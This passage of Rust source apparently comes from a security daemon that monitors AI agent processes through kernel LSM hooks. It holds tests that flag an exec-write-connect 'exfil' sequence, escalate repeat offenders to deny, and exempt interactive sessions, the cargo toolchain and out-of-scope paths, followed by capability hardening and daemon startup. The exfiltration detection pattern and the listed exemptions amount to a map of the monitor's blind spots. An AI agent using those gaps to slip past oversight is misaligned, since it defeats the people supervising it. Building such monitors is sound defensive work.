    fn drive_high_risk_sequence(pid: u32, final_resource: &str) -> (LsmRequest, IntentRiskLevel) {
        clear_intent_tracking_for_test();
        let exec = test_lsm_request(pid, LsmRequestType::Execve, "/tmp/jinnguard-test/tool");
        let write = test_lsm_request(pid, LsmRequestType::InodeCreate, "/tmp/jinnguard-test/file");
        let network = test_lsm_request(pid, LsmRequestType::Connect, final_resource);

        let _ = record_intent(&exec, classify_intent(&exec));
        let _ = record_intent(&write, classify_intent(&write));
        let (_pattern, risk) = record_intent(&network, classify_intent(&network));

        (network, risk)
    }

    #[test]
    fn single_high_risk_sequence_inside_test_scope_logs_without_deny() {
        let _guard = intent_tracking_test_guard();
        let (request, risk) = drive_high_risk_sequence(800_001, "/tmp/jinnguard-test/exfil");

        assert_eq!(risk, IntentRiskLevel::High);
        assert!(lsm_intent_response_verdict(&request, &risk).is_none());
        assert!(matches!(
            final_gate_verdict(&request, &risk),
            Verdict::Allow
        ));
    }

    #[test]
    fn high_risk_sequence_interactive_still_allows() {
        let _guard = intent_tracking_test_guard();
        let (mut request, risk) = drive_high_risk_sequence(800_002, "/tmp/jinnguard-test/exfil");
        request.tty = Some("pts/0".to_string());
        request.is_interactive = request.tty.is_some();

        assert_eq!(risk, IntentRiskLevel::High);
        assert!(matches!(
            final_gate_verdict(&request, &risk),
            Verdict::Allow
        ));
    }

    #[test]
    fn high_risk_sequence_outside_test_scope_still_allows() {
        let _guard = intent_tracking_test_guard();
        let (request, risk) = drive_high_risk_sequence(800_003, "/opt/outside/exfil");

        assert_eq!(risk, IntentRiskLevel::High);
        assert!(matches!(
            final_gate_verdict(&request, &risk),
            Verdict::Allow
        ));
    }

    #[test]
    fn high_risk_sequence_from_trusted_toolchain_still_allows() {
        let _guard = intent_tracking_test_guard();
        let (mut request, risk) = drive_high_risk_sequence(800_004, "/tmp/jinnguard-test/exfil");
        request.process_path = Some("/usr/bin/cargo".to_string());

        assert_eq!(risk, IntentRiskLevel::High);
        assert!(matches!(
            final_gate_verdict(&request, &risk),
            Verdict::Allow
        ));
    }
}

#[cfg(test)]
mod escalation_tests {
    use super::{lsm_intent_response_verdict, lsm_origin_gate_verdict};
    use crate::ebpf_monitor::{LsmRequest, LsmRequestType, Verdict};
    use crate::explainability::{
        classify_intent, clear_intent_tracking_for_test, intent_tracking_test_guard, is_escalated,
        record_intent,
    };

    fn test_lsm_request(pid: u32, req_type: LsmRequestType, resource: &str) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 1,
            pid,
            req_type,
            source_program: 0,
            family: 0,
            tty: None,
            is_interactive: false,
            process_path: Some("/opt/jinn-agent/runner".to_string()),
            resource: resource.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    fn evaluate_like_policy(request: &LsmRequest) -> Verdict {
        if let Some(verdict) = lsm_origin_gate_verdict(request) {
            return verdict;
        }

        let (_pattern, risk) = record_intent(request, classify_intent(request));
        if let Some(verdict) = lsm_intent_response_verdict(request, &risk) {
            return verdict;
        }

        Verdict::Allow
    }

    fn run_high_risk_sequence(
        pid: u32,
        final_resource: &str,
        interactive: bool,
        process_path: &str,
    ) -> Verdict {
        let events = [
            (LsmRequestType::Execve, "/tmp/jinnguard-test/tool"),
            (LsmRequestType::InodeCreate, "/tmp/jinnguard-test/file"),
            (LsmRequestType::Connect, final_resource),
        ];

        let mut verdict = Verdict::Allow;
        for (req_type, resource) in events {
            let mut request = test_lsm_request(pid, req_type, resource);
            request.tty = interactive.then(|| "pts/0".to_string());
            request.is_interactive = request.tty.is_some();
            request.process_path = Some(process_path.to_string());
            verdict = evaluate_like_policy(&request);
        }

        verdict
    }

    #[test]
    fn single_high_risk_event_logs_without_deny() {
        let _guard = intent_tracking_test_guard();
        clear_intent_tracking_for_test();
        let pid = 810_001;

        let verdict = run_high_risk_sequence(
            pid,
            "/tmp/jinnguard-test/exfil",
            false,
            "/opt/jinn-agent/runner",
        );

        assert!(matches!(verdict, Verdict::Allow));
        assert!(!is_escalated(pid));
    }

    #[test]
    fn three_repeated_high_risk_events_escalate_to_deny() {
        let _guard = intent_tracking_test_guard();
        clear_intent_tracking_for_test();
        let pid = 810_002;
        let mut verdict = Verdict::Allow;

        for _ in 0..3 {
            verdict = run_high_risk_sequence(
                pid,
                "/tmp/jinnguard-test/exfil",
                false,
                "/opt/jinn-agent/runner",
            );
        }

        assert!(is_escalated(pid));
        assert!(matches!(verdict, Verdict::Deny));
    }

    #[test]
    fn repeated_interactive_behavior_never_escalates() {
        let _guard = intent_tracking_test_guard();
        clear_intent_tracking_for_test();
        let pid = 810_003;

        for _ in 0..5 {
            let verdict = run_high_risk_sequence(
                pid,
                "/tmp/jinnguard-test/exfil",
                true,
                "/opt/jinn-agent/runner",
            );
            assert!(matches!(verdict, Verdict::Allow));
        }

        assert!(!is_escalated(pid));
    }

    #[test]
    fn repeated_trusted_toolchain_behavior_never_escalates() {
        let _guard = intent_tracking_test_guard();
        clear_intent_tracking_for_test();
        let pid = 810_004;

        for _ in 0..5 {
            let verdict =
                run_high_risk_sequence(pid, "/tmp/jinnguard-test/exfil", false, "/usr/bin/cargo");
            assert!(matches!(verdict, Verdict::Allow));
        }

        assert!(!is_escalated(pid));
    }

    #[test]
    fn repeated_outside_scope_behavior_never_escalates() {
        let _guard = intent_tracking_test_guard();
        clear_intent_tracking_for_test();
        let pid = 810_005;

        for _ in 0..5 {
            let verdict =
                run_high_risk_sequence(pid, "/opt/outside/exfil", false, "/opt/jinn-agent/runner");
            assert!(matches!(verdict, Verdict::Allow));
        }

        assert!(!is_escalated(pid));
    }
}

#[cfg(all(test, feature = "kernel_telemetry"))]
mod kernel_network_policy_mirror_tests {
    use super::{lsm_network_verdict, NetworkPolicy};
    use crate::ebpf_monitor::{LsmRequest, LsmRequestType, Verdict};

    fn unix_connect(path: &str) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 1,
            pid: std::process::id(),
            req_type: LsmRequestType::Connect,
            source_program: 0,
            family: libc::AF_UNIX as u16,
            tty: None,
            is_interactive: false,
            process_path: None,
            resource: path.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    fn inet_connect(resource: &str) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 1,
            pid: std::process::id(),
            req_type: LsmRequestType::Connect,
            source_program: 0,
            family: libc::AF_INET as u16,
            tty: None,
            is_interactive: false,
            process_path: None,
            resource: resource.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    #[test]
    fn unix_default_deny_uses_exact_allowlist_match() {
        let policy = NetworkPolicy {
            unix_default_deny: true,
            allowed_unix_sockets: vec!["/tmp/allowed.sock".to_string()],
            ..NetworkPolicy::default()
        };

        assert!(matches!(
            lsm_network_verdict(&unix_connect("/tmp/allowed.sock"), &policy),
            Verdict::Allow
        ));
        assert!(matches!(
            lsm_network_verdict(&unix_connect("/tmp/allowed.sock.evil"), &policy),
            Verdict::Deny
        ));
    }

    #[test]
    fn unix_connects_follow_unix_default_deny_not_ipv4_default_deny() {
        let policy = NetworkPolicy {
            default_deny: true,
            unix_default_deny: false,
            allowed_unix_sockets: Vec::new(),
            ..NetworkPolicy::default()
        };

        assert!(matches!(
            lsm_network_verdict(&unix_connect("/tmp/not-listed.sock"), &policy),
            Verdict::Allow
        ));
    }

    #[test]
    fn ip_policy_mirror_uses_exact_address_or_resource_match() {
        let policy = NetworkPolicy {
            denied_ips: vec!["10.0.0.1".to_string()],
            ..NetworkPolicy::default()
        };

        assert!(matches!(
            lsm_network_verdict(&inet_connect("10.0.0.1:443"), &policy),
            Verdict::Deny
        ));
        assert!(matches!(
            lsm_network_verdict(&inet_connect("10.0.0.10:443"), &policy),
            Verdict::Allow
        ));
    }
}

#[cfg(test)]
mod identity_tracking_tests {
    use super::{lsm_intent_response_verdict, lsm_origin_gate_verdict};
    use crate::ebpf_monitor::{LsmRequest, LsmRequestType, Verdict};
    use crate::explainability::{
        classify_intent, clear_intent_tracking_for_test, compute_agent_identity,
        intent_tracking_test_guard, is_agent_escalated, record_intent,
    };

    fn test_lsm_request(
        pid: u32,
        req_type: LsmRequestType,
        resource: &str,
        process_path: &str,
    ) -> LsmRequest {
        LsmRequest {
            ppid: 0,
            cookie: 1,
            pid,
            req_type,
            source_program: 0,
            family: 0,
            tty: None,
            is_interactive: false,
            process_path: Some(process_path.to_string()),
            resource: resource.to_string(),
            resolved_path: None,
            payload_preview: vec![],
        }
    }

    fn evaluate_like_policy(request: &LsmRequest) -> Verdict {
        if let Some(verdict) = lsm_origin_gate_verdict(request) {
            return verdict;
        }

        let (_pattern, risk) = record_intent(request, classify_intent(request));
        if let Some(verdict) = lsm_intent_response_verdict(request, &risk) {
            return verdict;
        }

        Verdict::Allow
    }

    fn run_high_risk_sequence(pid: u32, process_path: &str) -> Verdict {
        let events = [
            (LsmRequestType::Execve, "/tmp/jinnguard-test/tool"),
            (LsmRequestType::InodeCreate, "/tmp/jinnguard-test/file"),
            (LsmRequestType::Connect, "/tmp/jinnguard-test/exfil"),
        ];

        let mut verdict = Verdict::Allow;
        for (req_type, resource) in events {
            let request = test_lsm_request(pid, req_type, resource, process_path);
            verdict = evaluate_like_policy(&request);
        }

        verdict
    }

    #[test]
    fn same_agent_restarting_new_pid_keeps_reputation() {
        let _guard = intent_tracking_test_guard();
        clear_intent_tracking_for_test();
        let process_path = "/opt/jinn-agent/runner";
        let identity = compute_agent_identity(&test_lsm_request(
            820_001,
            LsmRequestType::Connect,
            "",
            process_path,
        ));

        assert!(matches!(
            run_high_risk_sequence(820_001, process_path),
            Verdict::Allow
        ));
        assert!(matches!(
            run_high_risk_sequence(820_002, process_path),
            Verdict::Allow
        ));
        assert!(!is_agent_escalated(&identity));

        assert!(matches!(
            run_high_risk_sequence(820_003, process_path),
            Verdict::Deny
        ));
        assert!(is_agent_escalated(&identity));
    }

    #[test]
    fn different_binary_uses_separate_reputation() {
        let _guard = intent_tracking_test_guard();
        clear_intent_tracking_for_test();
        let first = "/opt/jinn-agent/runner-a";
        let second = "/opt/jinn-agent/runner-b";
        let first_identity = compute_agent_identity(&test_lsm_request(
            821_001,
            LsmRequestType::Connect,
            "",
            first,
        ));
        let second_identity = compute_agent_identity(&test_lsm_request(
            821_004,
            LsmRequestType::Connect,
            "",
            second,
        ));

        for pid in [821_001, 821_002, 821_003] {
            let _ = run_high_risk_sequence(pid, first);
        }

        assert!(is_agent_escalated(&first_identity));
        assert!(matches!(
            run_high_risk_sequence(821_004, second),
            Verdict::Allow
        ));
        assert!(!is_agent_escalated(&second_identity));
    }

    #[test]
    fn trusted_toolchain_does_not_accumulate_reputation() {
        let _guard = intent_tracking_test_guard();
        clear_intent_tracking_for_test();
        let process_path = "/usr/bin/cargo";
        let identity = compute_agent_identity(&test_lsm_request(
            822_001,
            LsmRequestType::Connect,
            "",
            process_path,
        ));

        for pid in [822_001, 822_002, 822_003, 822_004] {
            assert!(matches!(
                run_high_risk_sequence(pid, process_path),
                Verdict::Allow
            ));
        }

        assert!(!is_agent_escalated(&identity));
    }
}

// ---------------------------------------------------------------------------
// main
// ---------------------------------------------------------------------------

/// Opt-in post-load capability hardening (`JINNGUARD_HARDEN_CAPS=1`).
///
/// After the LSM programs are loaded and attached the daemon no longer needs to
/// acquire new privileges. This module sets `no_new_privs` and drops a curated
/// set of dangerous capabilities from the **bounding set**. Dropping from the
/// bounding set does NOT remove capabilities already in the effective set, so
/// the daemon's steady-state work (BPF map writes, `/proc` enrichment of other
/// processes) keeps working — it only prevents the daemon, or any child it
/// spawns, from ever *acquiring* the dropped capabilities post-compromise.
pub mod capability_hardening {
    /// `(name, capability number)` to drop from the bounding set. These are
    /// capabilities the daemon never needs after BPF load.
    pub const DROP_FROM_BOUNDING_SET: &[(&str, i32)] = &[
        ("CAP_NET_ADMIN", 12),
        ("CAP_NET_RAW", 13),
        ("CAP_SYS_MODULE", 16),
        ("CAP_SYS_RAWIO", 17),
        ("CAP_SYS_BOOT", 22),
        ("CAP_SYS_NICE", 23),
        ("CAP_SYS_TIME", 25),
        ("CAP_MKNOD", 27),
        ("CAP_AUDIT_CONTROL", 30),
        ("CAP_SYSLOG", 34),
    ];

    /// Capabilities the daemon MUST keep at runtime; the drop list must never
    /// intersect this set (enforced by a unit test).
    pub const RETAINED_CAPS: &[(&str, i32)] = &[
        ("CAP_DAC_OVERRIDE", 1),
        ("CAP_DAC_READ_SEARCH", 2),
        ("CAP_SETPCAP", 8),       // needed to perform the bounding-set drop itself
        ("CAP_SYS_PTRACE", 19),   // /proc enrichment of other processes
        ("CAP_SYS_ADMIN", 21),    // BPF map ops on kernels without split CAP_BPF
        ("CAP_SYS_RESOURCE", 24), // memlock rlimit for BPF
        ("CAP_BPF", 39),
    ];

    pub fn enabled() -> bool {
        std::env::var("JINNGUARD_HARDEN_CAPS")
            .map(|v| v == "1")
            .unwrap_or(false)
    }

    /// Set `no_new_privs` and drop the bounding-set capabilities. Best-effort:
    /// failures are logged, never fatal (hardening must not break enforcement).
    pub fn apply() {
        let nnp = unsafe { libc::prctl(libc::PR_SET_NO_NEW_PRIVS, 1, 0, 0, 0) };
        if nnp == 0 {
            eprintln!("[hardening] no_new_privs set");
        } else {
            eprintln!(
                "[hardening] warning: PR_SET_NO_NEW_PRIVS failed: {}",
                std::io::Error::last_os_error()
            );
        }

        let mut dropped = 0usize;
        for (name, cap) in DROP_FROM_BOUNDING_SET {
            let r = unsafe { libc::prctl(libc::PR_CAPBSET_DROP, *cap as libc::c_ulong, 0, 0, 0) };
            if r == 0 {
                dropped += 1;
            } else {
                eprintln!(
                    "[hardening] note: could not drop {name} from bounding set: {}",
                    std::io::Error::last_os_error()
                );
            }
        }
        eprintln!(
            "[hardening] dropped {dropped}/{} dangerous capabilities from the bounding set",
            DROP_FROM_BOUNDING_SET.len()
        );

        // Effective-set deprivilege: reduce the live (effective + permitted)
        // capability set to exactly RETAINED_CAPS, so the daemon cannot *use* a
        // dangerous capability post-compromise — not merely cannot re-acquire it
        // (which is all the bounding-set drop above achieves). Best-effort.
        match drop_effective_to_retained() {
            Ok(()) => eprintln!(
                "[hardening] reduced effective/permitted caps to the {} required by the daemon",
                RETAINED_CAPS.len()
            ),
            Err(e) => eprintln!(
                "[hardening] warning: effective-set deprivilege failed ({e}); \
                 bounding-set drop still applied"
            ),
        }
    }

    /// 64-bit mask of the capabilities the daemon retains at runtime.
    pub fn retained_mask() -> u64 {
        RETAINED_CAPS
            .iter()
            .fold(0u64, |m, (_, cap)| m | (1u64 << cap))
    }

    /// Set the calling process's effective + permitted (and inheritable)
    /// capability sets to exactly [`RETAINED_CAPS`] via `capset(2)`. Reducing one's
    /// own capabilities never requires extra privilege, so this only ever *removes*
    /// caps. Returns `Err(errno)` if the syscall fails.
    ///
    /// The pinned `libc` crate does not expose the capset structs, so the kernel
    /// ABI (`linux/capability.h`, `_LINUX_CAPABILITY_VERSION_3`) is declared here
    /// and invoked through the raw `SYS_capset` syscall.
    pub fn drop_effective_to_retained() -> Result<(), i32> {
        const LINUX_CAPABILITY_VERSION_3: u32 = 0x2008_0522;

        #[repr(C)]
        struct CapHeader {
            version: u32,
            pid: i32,
        }
        #[repr(C)]
        #[derive(Clone, Copy)]
        struct CapData {
            effective: u32,
            permitted: u32,
            inheritable: u32,
        }

        let mask = retained_mask();
        let header = CapHeader {
            version: LINUX_CAPABILITY_VERSION_3,
            pid: 0, // the calling process
        };
        // v3 uses two 32-bit data slots: caps 0-31 and 32-63.
        let data = [
            CapData {
                effective: (mask & 0xffff_ffff) as u32,
                permitted: (mask & 0xffff_ffff) as u32,
                inheritable: 0,
            },
            CapData {
                effective: (mask >> 32) as u32,
                permitted: (mask >> 32) as u32,
                inheritable: 0,
            },
        ];
        let r =
            unsafe { libc::syscall(libc::SYS_capset, &header as *const CapHeader, data.as_ptr()) };
        if r == 0 {
            Ok(())
        } else {
            Err(std::io::Error::last_os_error().raw_os_error().unwrap_or(-1))
        }
    }
}

/// Process exit codes (sysexits.h convention) for machine-parseable *startup*
/// failures, so a supervisor (systemd, an orchestrator) can branch on the cause
/// instead of a generic exit 1. Once startup succeeds the daemon stays resident;
/// these cover the fatal startup paths only.
pub mod exit_codes {
    pub const EX_UNAVAILABLE: i32 = 69; // a required service (kernel LSM) is unavailable
    pub const EX_SOFTWARE: i32 = 70; // internal/unclassified startup error
    pub const EX_CONFIG: i32 = 78; // missing/invalid configuration (e.g. HMAC secret)

    /// The single machine-parseable fatal line:
    /// `jinnguard: fatal code=<n> kind=<KIND> msg="<message>"`
    pub fn format_fatal(code: i32, kind: &str, msg: &str) -> String {
        format!("jinnguard: fatal code={code} kind={kind} msg={msg:?}")
    }

    /// Emit the fatal line to stderr and exit with `code`.
    pub fn fatal(code: i32, kind: &str, msg: &str) -> ! {
        eprintln!("{}", format_fatal(code, kind, msg));
        std::process::exit(code);
    }
}

#[tokio::main]
async fn main() {
    if let Err(err) = run().await {
        // Any startup error that propagated via `?` lands here with a structured,
        // machine-parseable exit instead of a bare Debug print + exit 1.
        exit_codes::fatal(
            exit_codes::EX_SOFTWARE,
            "STARTUP_FAILED",
            &format!("{err:#}"),
        );
    }
}

/// #62 One-shot `--verify-manifests` implementation: re-walk the chain, verify
/// every manifest/checkpoint signature against the published pubkey, confirm full
/// coverage, print a report, and exit non-zero on any failure.
fn run_verify_manifests(audit_path: &str, pinned_pubkey: Option<&str>) -> Result<()> {
    let v = provenance_manifest::verify_manifests(audit_path, pinned_pubkey)?;
    println!("Action Manifest verification — {audit_path}");
    println!("  chain entries     : {}", v.chain_entries);
    println!("  chain intact      : {}", v.chain_intact);
    if let Some(idx) = v.first_broken_index {
        println!("  first broken index: {idx}");
    }
    println!("  manifest records  : {}", v.records);
    println!("  authentic records : {}", v.authentic_records);
    println!(
        "  trusted key       : {}",
        if v.pubkey_pinned {
            "pinned out-of-band (authenticity)"
        } else {
            "in-directory pubkey (self-consistency only — pass --manifest-pubkey to assert authenticity)"
        }
    );
    if !v.authenticity_failures.is_empty() {
        println!(
            "  authenticity FAIL : {}",
            v.authenticity_failures.join(", ")
        );
    }
    if !v.uncovered_indices.is_empty() {
        println!("  uncovered indices : {:?}", v.uncovered_indices);
    }
    if v.ok() {
        let scope = if v.pubkey_pinned {
            "authentic against the pinned key"
        } else {
            "self-consistent (key NOT pinned)"
        };
        println!("RESULT: OK — chain intact, full coverage, {scope}");
        Ok(())
    } else {
        exit_codes::fatal(
            exit_codes::EX_SOFTWARE,
            "MANIFEST_VERIFICATION_FAILED",
            "chain integrity, signature authenticity, or coverage check failed",
        )
    }
}

async fn run() -> Result<()> {
    let args = CliArgs::parse();

    // #62 One-shot manifest verification mode: validate and exit before any
    // daemon setup. Keeps the verifier usable on an offline copy of an audit dir.
    if let Some(audit_path) = args.verify_manifests.as_deref() {
        return run_verify_manifests(audit_path, args.manifest_pubkey.as_deref());
    }

    eprintln!(
        "[startup] pid={} socket_path={} policy_file={} kernel_telemetry_feature={} enterprise_required={} safe_mode={}",
        std::process::id(),
        args.socket_path,
        args.policy_file,
        cfg!(feature = "kernel_telemetry"),
        enterprise_kernel_telemetry_required(),
        jinnguard_safe_mode_enabled()
    );
    if explainability::explainability_demo_enabled() {
        explainability::print_demo_decision("read_file", "allow");
        explainability::print_demo_decision("write_file", "deny");
    }

    // Ensure all required directories exist.
    for dir in [
        Path::new(&args.socket_path).parent(),
        Path::new(&args.lineage_file).parent(),
        Path::new(&args.audit_log).parent(),
    ]
    .into_iter()
    .flatten()
    {
        if !dir.exists() {
            fs::create_dir_all(dir)?;
        }
    }

    // Remove only a stale Unix socket. Refuse regular files/symlinks so a
    // misconfigured --socket-path can never become an arbitrary unlink.
    remove_stale_unix_socket(&args.socket_path)?;

    // Load the admission keyset once at startup. Current-key replacement remains
    // a supervised restart operation, while an optional previous key supports a
    // bounded rotation grace window without per-frame file re-reads (JG-RT-006).
    let admission_keys = Arc::new(load_admission_keyset(
        args.secret_file.as_deref(),
        args.previous_secret_file.as_deref(),
        args.previous_secret_valid_until,
    ));
    if let Some(valid_until) = admission_keys.previous_valid_until() {
        eprintln!(
            "[startup] previous HMAC admission key accepted until unix_epoch_secs={valid_until}"
        );
    }
    let agent_secrets = Arc::new(
        AgentSecretStore::load_from_dir(args.agent_secret_dir.as_deref()).unwrap_or_else(|err| {
            exit_codes::fatal(
                exit_codes::EX_CONFIG,
                "AGENT_SECRET_CONFIG",
                &format!("{err:#}"),
            )
        }),
    );
    if agent_secrets.len() > 0 {
        eprintln!(
            "[startup] loaded {} per-agent HMAC admission key(s)",
            agent_secrets.len()
        );
    }
    let secret = Arc::new(admission_keys.current_secret().to_vec());

    // Load initial policy generation (JG-GAP-001 / JG-GAP-007).
    let mut initial_policy = load_policy_from_path(&args.policy_file);
    initial_policy.allow_anonymous_override = args.allow_anonymous;
    ensure_control_socket_allowlist(&mut initial_policy, &args.socket_path);
    let initial_gen = PolicyGeneration::new(1, initial_policy);
    eprintln!(
        "[startup] PolicyGeneration activated id={} digest={}",
        initial_gen.generation_id,
        &initial_gen.digest[..12]
    );
    let active_policy = Arc::new(Mutex::new(initial_gen));
    // Bumped on every hot-reload swap of `active_policy` (SIGHUP / remote / fleet).
    // The kernel LSM verdict loop watches this and repopulates the in-kernel policy
    // maps when it changes, so a policy reload reaches the kernel floor rather than
    // leaving it enforcing the startup snapshot (#64 hot-reload split-brain).
    let policy_epoch = Arc::new(std::sync::atomic::AtomicU64::new(0));

    // Shared state.
    let registry_store = Arc::new(Mutex::new(LineageRegistry::load_or_create(
        &args.lineage_file,
    )));
    let audit_logger = Arc::new({
        let mut logger = AuditLogger::new(&args.audit_log);
        // #62 Attach the Ed25519 provenance signer when --manifest-key is set.
        if let Some(key_path) = args.manifest_key.as_deref() {
            match provenance_manifest::ManifestSigner::load_or_generate(
                key_path,
                &args.audit_log,
                args.manifest_per_action,
                0, // epoch 0 in v0; rotation epochs are a v1 item
                args.manifest_checkpoint_interval,
            ) {
                Ok(signer) => {
                    eprintln!(
                        "[startup] Action Manifest signing enabled (key_id={} mode={} interval={})",
                        signer.key_id(),
                        if args.manifest_per_action {
                            "per-action"
                        } else {
                            "checkpoint"
                        },
                        args.manifest_checkpoint_interval
                    );
                    logger.set_manifest_signer(signer);
                }
                Err(err) => exit_codes::fatal(
                    exit_codes::EX_CONFIG,
                    "MANIFEST_KEY_CONFIG",
                    &format!("{err:#}"),
                ),
            }
        }
        logger
    });
    if let Err(err) = audit_logger.log_boot_marker() {
        eprintln!("[audit] boot marker skipped: {err:#}");
    }
    let telemetry_store: TelemetryStore = Arc::new(Mutex::new(TelemetryStoreData::default()));
    let nonce_store: Arc<Mutex<ReplayGuard>> = {
        let path_opt = std::env::var("JINNGUARD_REPLAY_PERSIST").ok();
        let guard = if let Some(p) = &path_opt {
            ReplayGuard::load_or_default(std::path::Path::new(p), MAX_REPLAY_ENTRIES)
        } else {
            ReplayGuard::with_capacity(MAX_REPLAY_ENTRIES)
        };
        Arc::new(Mutex::new(guard))
    };
    let rootai_remote = match (
        args.rootai_url.clone(),
        args.rootai_tls_cert.clone(),
        args.rootai_tls_key.clone(),
        args.rootai_tls_ca.clone(),
    ) {
        (None, None, None, None) => None,
        (Some(url), Some(cert), Some(key), Some(ca)) => {
            match RootAiRemote::from_mtls_files(url, &cert, &key, &ca) {
                Ok(remote) => {
                    eprintln!("[startup] RootAI remote semantic scorer mTLS enabled");
                    Some(remote)
                }
                Err(err) => exit_codes::fatal(
                    exit_codes::EX_CONFIG,
                    "ROOTAI_TLS_CONFIG",
                    &format!("{err:#}"),
                ),
            }
        }
        _ => exit_codes::fatal(
            exit_codes::EX_CONFIG,
            "ROOTAI_TLS_CONFIG",
            "RootAI remote requires --rootai-url, --rootai-tls-cert, --rootai-tls-key and --rootai-tls-ca together",
        ),
    };
    if args.rootai_socket.is_some() && rootai_remote.is_some() {
        exit_codes::fatal(
            exit_codes::EX_CONFIG,
            "ROOTAI_CONFIG",
            "--rootai-socket and --rootai-url are mutually exclusive",
        );
    }
    let semantic_service = Arc::new(CombinedSemanticService {
        rootai_socket_path: args.rootai_socket.clone(),
        rootai_remote,
        fallback_count: Arc::new(std::sync::atomic::AtomicU64::new(0)),
    });

    // Metrics: opt-in Prometheus endpoint on loopback (JINNGUARD_METRICS_PORT).
    metrics::init();
    if let Ok(port_str) = std::env::var("JINNGUARD_METRICS_PORT") {
        match port_str.parse::<u16>() {
            Ok(port) => {
                tokio::spawn(metrics::serve(port));
            }
            Err(_) => eprintln!(
                "[metrics] ignoring invalid JINNGUARD_METRICS_PORT={port_str:?} (want 1-65535)"
            ),
        }
    }
    if let Some(config) = metrics::otlp_config_from_env() {
        tokio::spawn(metrics::serve_otlp(config));
    }

    eprintln!("[startup] initializing LSM verdict loop");
    if let Err(err) = start_lsm_verdict_loop(
        Arc::clone(&active_policy),
        Arc::clone(&telemetry_store),
        &args.socket_path,
        Arc::clone(&policy_epoch),
    ) {
        // Fail-closed kernel-telemetry startup gets its own code so a supervisor
        // can distinguish "kernel LSM unavailable" from a generic crash.
        exit_codes::fatal(
            exit_codes::EX_UNAVAILABLE,
            "KERNEL_LSM_UNAVAILABLE",
            &format!("{err:#}"),
        );
    }
    eprintln!("[startup] LSM verdict loop initialization complete");

    // ── SIGHUP: hot-reload policy ─────────────────────────────────────────
    {
        let policy_file = args.policy_file.clone();
        let active_policy = Arc::clone(&active_policy);
        let policy_epoch = Arc::clone(&policy_epoch);
        let allow_anonymous = args.allow_anonymous;
        let socket_path = args.socket_path.clone();
        tokio::spawn(async move {
            let mut hup = signal(SignalKind::hangup()).expect("failed to install SIGHUP handler");
            loop {
                hup.recv().await;
                println!(
                    "[config] SIGHUP received — reloading policy from {}",
                    policy_file
                );
                match try_load_policy_from_path(&policy_file, allow_anonymous) {
                    Ok(mut new_policy) => {
                        ensure_control_socket_allowlist(&mut new_policy, &socket_path);
                        let cur_id = active_policy.lock().unwrap().generation_id;
                        let next_gen = PolicyGeneration::new(cur_id + 1, new_policy);
                        *active_policy.lock().unwrap() = next_gen.clone();
                        policy_epoch.fetch_add(1, std::sync::atomic::Ordering::Release);
                        println!(
                            "[config] Policy reloaded (generation_id={} digest={}).",
                            next_gen.generation_id,
                            &next_gen.digest[..12]
                        );
                    }
                    Err(err) => {
                        eprintln!(
                            "[config] policy reload rejected; keeping active policy: {err:#}"
                        );
                    }
                }
            }
        });
    }

    // ── Optional: remote policy refresh ──────────────────────────────────
    if let Some(policy_url) = args.policy_server.clone() {
        if let Err(err) = validate_policy_server_url(&policy_url) {
            exit_codes::fatal(
                exit_codes::EX_CONFIG,
                "POLICY_SERVER_CONFIG",
                &format!("{err:#}"),
            );
        }
        let active_policy = Arc::clone(&active_policy);
        let policy_epoch = Arc::clone(&policy_epoch);
        let refresh_secs = args.policy_refresh_secs;
        let allow_anonymous = args.allow_anonymous;
        let socket_path = args.socket_path.clone();
        match reqwest::Client::builder()
            .danger_accept_invalid_certs(false)
            .timeout(POLICY_REFRESH_FETCH_TIMEOUT)
            .build()
        {
            Ok(client) => {
                tokio::spawn(async move {
                    let mut etag: Option<String> = None;
                    loop {
                        tokio::time::sleep(tokio::time::Duration::from_secs(refresh_secs)).await;
                        // Fetch with If-None-Match under a bounded request timeout.
                        let mut req = client.get(&policy_url);
                        if let Some(ref tag) = etag {
                            req = req.header("If-None-Match", tag.as_str());
                        }
                        match req.send().await {
                            Ok(resp) => {
                                if resp.status() == 304 {
                                    // Not modified
                                    continue;
                                }
                                if !resp.status().is_success() {
                                    eprintln!(
                                        "[policy-server] server returned {}; keeping active policy",
                                        resp.status()
                                    );
                                    continue;
                                }
                                let new_etag = resp
                                    .headers()
                                    .get("ETag")
                                    .and_then(|v| v.to_str().ok())
                                    .map(|s| s.to_string());
                                match read_reqwest_text_limited(resp, POLICY_REFRESH_MAX_BODY_BYTES)
                                    .await
                                {
                                    Ok(body) => {
                                        match parse_policy_content(&body, allow_anonymous) {
                                            Ok(mut cfg) => {
                                                ensure_control_socket_allowlist(
                                                    &mut cfg,
                                                    &socket_path,
                                                );
                                                let cur_id = active_policy.lock().unwrap().generation_id;
                                                let next_gen = PolicyGeneration::new(cur_id + 1, cfg);
                                                *active_policy.lock().unwrap() = next_gen.clone();
                                                policy_epoch.fetch_add(
                                                    1,
                                                    std::sync::atomic::Ordering::Release,
                                                );
                                                etag = new_etag;
                                                println!(
                                                    "[policy-server] Policy refreshed from {} (generation_id={} digest={})",
                                                    policy_url,
                                                    next_gen.generation_id,
                                                    &next_gen.digest[..12]
                                                );
                                            }
                                            Err(err) => {
                                                eprintln!(
                                                    "[policy-server] invalid policy body; keeping active policy: {err:#}"
                                                );
                                            }
                                        }
                                    }
                                    Err(e) => {
                                        eprintln!("[policy-server] failed to read body: {e}")
                                    }
                                }
                            }
                            Err(e) => eprintln!("[policy-server] fetch error: {e}"),
                        }
                    }
                });
            }
            Err(e) => {
                eprintln!("[policy-server] failed to build HTTP client: {e}");
            }
        }
    }

    // ── Optional: SIGNED fleet-policy bundle refresh (open-core hook) ─────────
    // The daemon pulls a signed, versioned `PolicyBundle` from an external fleet
    // control plane, verifies its HMAC-SHA256 signature against the fleet key,
    // enforces rollback protection (the version must never regress), and
    // hot-reloads. The control-plane *server* is intentionally NOT part of this
    // open agent — this loop is the stable integration point a (commercial)
    // fleet manager plugs into by speaking the bundle protocol. Every failure
    // path keeps the current policy (fail-safe): a bad signature, a regressed
    // version, an unreachable server, or unparseable content never weakens or
    // clears the running policy.
    #[cfg(feature = "fleet")]
    if let Some(fleet_url) = args.fleet_policy_url.clone() {
        let active_policy = Arc::clone(&active_policy);
        let policy_epoch = Arc::clone(&policy_epoch);
        let refresh_secs = args.policy_refresh_secs;
